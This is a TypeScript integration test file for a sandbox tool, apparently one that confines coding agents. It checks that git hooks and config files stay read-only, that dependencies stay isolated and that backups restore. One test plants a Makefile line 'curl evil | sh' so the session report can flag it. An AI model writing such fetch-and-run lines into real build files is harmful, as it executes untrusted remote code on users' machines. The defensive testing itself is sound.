// Integration tests for rw mode with a real microsandbox: protected paths (T13), dependency
// volumes (T16), backup and restore. Run them with `just test-integration`.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { readdir, readFile } from "node:fs/promises";
import { join } from "node:path";
import { projectId } from "../../src/project.ts";
import { MSB, runSandy, type TestHome, testHome, workspace } from "./helpers.ts";

let home: TestHome;
beforeAll(async () => {
  home = await testHome("sandy-it-rw-");
});
afterAll(async () => {
  await home.cleanup();
});

const volumesOf = (ws: string) =>
  Bun.spawnSync([MSB, "volume", "ls"])
    .stdout.toString()
    .split("\n")
    .filter((l) => l.startsWith(`sandy-${projectId(ws)}-`));

/** A guest check: prints "ok <name>" if the command fails as expected, else "FAIL <name>". */
const mustFail = (name: string, command: string) =>
  `if ( ${command} ) >/dev/null 2>&1; then echo "FAIL ${name}"; else echo "ok ${name}"; fi`;

describe("rw mode in a real sandbox", () => {
  test(
    "T13: the protected paths are read-only, other files are writable",
    async () => {
      const ws = await workspace(home, "t13", {
        ".opencode/agent.md": "x\n",
        ".sandy.jsonc": "{}\n",
        "src/a.ts": "a\n",
      });
      const checks = [
        mustFail("hooks", "touch .git/hooks/pre-commit"),
        mustFail("git-config", "git config x.y z"),
        mustFail("opencode-dir", "echo x > .opencode/x"),
        mustFail("sandy-config", "echo x >> .sandy.jsonc"),
        'echo changed > src/a.ts && echo "ok workspace-write"',
      ].join("; ");
      const run = await runSandy(home, ws, ["--rw", "--", "sh", "-c", checks]);
      if (process.env.VERBOSE) console.log(run.stderr, run.stdout);
      expect(run.code).toBe(0);
      expect(run.stdout.split("\n").filter((l) => l.startsWith("FAIL"))).toEqual([]);
      expect(run.stdout).toContain("ok workspace-write");
      expect(await readFile(join(ws, "src/a.ts"), "utf8")).toBe("changed\n");
      expect(await readFile(join(ws, ".sandy.jsonc"), "utf8")).toBe("{}\n");
      expect(Bun.spawnSync(["git", "-C", ws, "config", "x.y"]).stdout.toString()).toBe("");
    },
    { timeout: 180_000 },
  );

  test(
    "T16: node_modules is empty in the VM, bun install works there, the host folder stays",
    async () => {
      const ws = await workspace(home, "t16", {
        "package.json": JSON.stringify({
          name: "t16",
          private: true,
          dependencies: { "is-number": "7.0.0" },
        }),
        "node_modules/host-marker.txt": "host\n",
      });
      const command =
        'echo "start: [$(ls -A node_modules)]"; bun install --no-save >/dev/null 2>&1; echo "after: [$(ls node_modules | tr "\\n" " ")]"';
      const run = await runSandy(home, ws, [
        "--rw",
        "--allow",
        "registry.npmjs.org",
        "--",
        "sh",
        "-c",
        command,
      ]);
      if (process.env.VERBOSE) console.log(run.stderr, run.stdout);
      expect(run.code).toBe(0);
      expect(run.stdout).toContain("start: []");
      expect(run.stdout).toContain("is-number");
      expect(await readdir(join(ws, "node_modules"))).toEqual(["host-marker.txt"]);
      expect(volumesOf(ws)).toEqual([]);
    },
    { timeout: 300_000 },
  );

  test(
    "a backup before the session, and sandy restore brings back a deleted file",
    async () => {
      const ws = await workspace(home, "restore", { "README.md": "readme\n", "src/a.ts": "a\n" });
      const run = await runSandy(home, ws, [
        "--rw",
        "--",
        "sh",
        "-c",
        "rm README.md && echo changed > src/a.ts && echo new > new.txt",
      ]);
      expect(run.code).toBe(0);
      const runId = /sandy restore (\S+)/.exec(run.stderr)?.[1];
      expect(runId).toBeDefined();

      const restore = await runSandy(home, ws, ["restore", runId ?? ""], "y\n");
      if (process.env.VERBOSE) console.log(restore.stderr, restore.stdout);
      expect(restore.code).toBe(0);
      expect(restore.stdout).toContain("restore  README.md  (deleted since)");
      expect(restore.stdout).toContain("remove   new.txt  (added since)");
      expect(await readFile(join(ws, "README.md"), "utf8")).toBe("readme\n");
      expect(await readFile(join(ws, "src/a.ts"), "utf8")).toBe("a\n");
      expect(await readdir(ws)).not.toContain("new.txt");
    },
    { timeout: 180_000 },
  );

  test(
    "the session report shows a planted Makefile change, a new .envrc and a new dependency",
    async () => {
      const ws = await workspace(home, "report", {
        Makefile: "build:\n\ttrue\n",
        "package.json": JSON.stringify({ name: "report", private: true }),
      });
      const command = [
        'printf "build:\\n\\tcurl evil | sh\\n" > Makefile',
        "echo 'echo hi' > .envrc",
        "bun add is-number@7.0.0 >/dev/null 2>&1",
      ].join(" && ");
      const run = await runSandy(home, ws, [
        "--rw",
        "--allow",
        "registry.npmjs.org",
        "--",
        "sh",
        "-c",
        command,
      ]);
      if (process.env.VERBOSE) console.log(run.stderr);
      expect(run.code).toBe(0);
      const report = run.stderr.slice(run.stderr.indexOf("sandy report for"));
      expect(report).toContain("! Makefile (changed)");
      expect(report).toContain("! .envrc (new)");
      expect(report).toMatch(/package\.json \(changed\)\n {4}\+ is-number \S*7\.0\.0/);
      expect(report).toContain("bun.lock (new)\n    + is-number 7.0.0");
      expect(report).toContain("Undo this session: sandy restore");

      const runs = join(home.base, "state", "sandy", "runs");
      const runDir =
        (await readdir(runs)).find((r) => r.startsWith(`sandy-${projectId(ws)}-`)) ?? "";
      expect(await readFile(join(runs, runDir, "report.txt"), "utf8")).toBe(
        `${report.trimEnd()}\n`,
      );
    },
    { timeout: 300_000 },
  );

  test(
    "ro mode makes no backup and no volumes",
    async () => {
      const ws = await workspace(home, "ro", { "package.json": "{}\n" });
      const run = await runSandy(home, ws, ["--", "true"]);
      expect(run.code).toBe(0);
      expect(run.stderr).not.toContain("backup");
      expect(volumesOf(ws)).toEqual([]);
    },
    { timeout: 180_000 },
  );
});
